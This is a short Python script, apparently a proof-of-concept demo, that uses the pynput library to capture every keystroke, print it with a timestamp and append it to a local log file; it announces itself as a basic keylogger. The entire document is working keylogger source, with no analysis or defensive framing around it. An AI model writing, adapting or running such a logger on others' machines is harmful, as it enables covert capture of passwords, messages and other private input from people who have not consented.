from pynput import keyboard
import datetime

log_file = "proof_keystrokes.log"

def on_key(key):
    now = datetime.datetime.now().strftime("%H:%M:%S")
    try:
        char = key.char
        print(f"✅ '{char}' [{now}]")
    except:
        skey = str(key).split('.')[-1]
        print(f"🔑 [{skey}] [{now}]")
        char = f"[{skey}]"
    
    with open(log_file, "a") as f:
        f.write(f"{now}|{char}\n")

print("🎯 BASIC KEYLOGGER RUNNING - Ctrl+C to stop")
print(f"📝 Logging to: {log_file}")

with keyboard.Listener(on_press=on_key) as l:
    l.join()
